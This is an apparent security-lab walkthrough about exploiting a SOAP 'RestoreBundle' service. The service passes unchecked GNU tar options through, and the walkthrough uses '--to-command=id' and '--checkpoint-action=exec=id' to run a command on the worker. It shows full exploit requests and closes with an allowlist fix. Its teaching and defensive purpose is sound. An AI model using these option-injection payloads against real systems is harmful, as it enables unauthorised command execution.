# Walkthrough — Legacy agent service: an array of extract options

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AgentBundles` ·
**Worker:** `bundle-agent-01` (Debian, GNU tar 1.35, no shell)

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AgentBundles?wsdl"
   ```

   - `ListBundles` lists the configuration bundles;
   - `RestoreBundle(bundleName, options)` restores one; `options` is of type `tns:ArrayOfString` — a sequence of
     `<item>` elements — documented as "extra extract options, one per item, for example --strip-components=1";
   - the response returns `files`, `exitCode` and the program's `output`.

## 2. Use the service normally

2. A helper that sends a `RestoreBundle` with any options:

   ```bash
   restore() {   # restore <option> ...
     items=$(for o in "$@"; do printf '<item>%s</item>' "$o"; done)
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H 'SOAPAction: "urn:nexaops:agent:bundles:v1/RestoreBundle"' --data-binary @- "$NX/soap/AgentBundles" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:bundles:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>
       <t:RestoreBundle><bundleName>fra1-mon-01-config.tar</bundleName><options>$items</options></t:RestoreBundle>
     </soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   restore
   restore --strip-components=1 -v
   ```

   The first call lists `fra1-mon-01/agent.yaml`, `fra1-mon-01/checks/http.yaml` and `…/tcp.yaml` under
   `/srv/agent/restore/fra1-mon-01-config`; the second drops the top folder, and `-v` makes `output` list the
   members as tar extracts them — the options go to the `tar` program.

## 3. Look for the check

3. Separators are pointless here (no shell), so test what reaches tar:

   ```bash
   restore 'id'                # soap:Client "Each option must start with '-': id"
   restore --version           # output: "tar (GNU tar) 1.35" — any option is accepted
   ```

   The only check is the leading `-`, and `--version` proves the item is passed to GNU tar as an option.

## 4. Execute the objective

4. GNU tar can hand each archive member to a program instead of writing it:

   ```bash
   restore --to-command=id
   ```

   `output` holds `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)` three times — once per
   file in the bundle — and `files` is empty, because nothing was written. `--checkpoint=1` together with
   `--checkpoint-action=exec=id` (two items) works too.

As raw HTTP:

```http
POST /soap/AgentBundles HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:bundles:v1/RestoreBundle"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:bundles:v1">
  <soapenv:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
        <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
    </wsse:Security>
  </soapenv:Header>
  <soapenv:Body>
    <t:RestoreBundle>
      <bundleName>fra1-mon-01-config.tar</bundleName>
      <options><item>--to-command=id</item></options>
    </t:RestoreBundle>
  </soapenv:Body>
</soapenv:Envelope>
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to, including calls made
by tar's `sh -c`. The Academy marks the lab solved when `bundle-agent-01` reports an `id` execution inside a
`bundles.restore` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `restore` and `restore --strip-components=1 -v` still work.
3. `restore --to-command=id` now gets a `soap:Client` fault: "Unsupported option '--to-command=id'. Allowed:
   --strip-components=0-3, --keep-old-files, --overwrite, --verbose (-v), --touch (-m)."

## Why the fix works

```python
STRIP_RE = re.compile(r"--strip-components=[0-3]")
FLAG_OPTIONS = ("--keep-old-files", "--overwrite", "--verbose", "-v", "--touch", "-m")
for option in options:
    if not (STRIP_RE.fullmatch(option) or option in FLAG_OPTIONS):
        raise UserError(f"Unsupported option {option!r}. Allowed: …")
```

An argument vector keeps a shell from parsing the values, but each value is still read by tar, and tar's
option set includes several ways to run programs. Only an allowlist of the options the feature needs — with
their values checked — keeps the caller inside that feature.
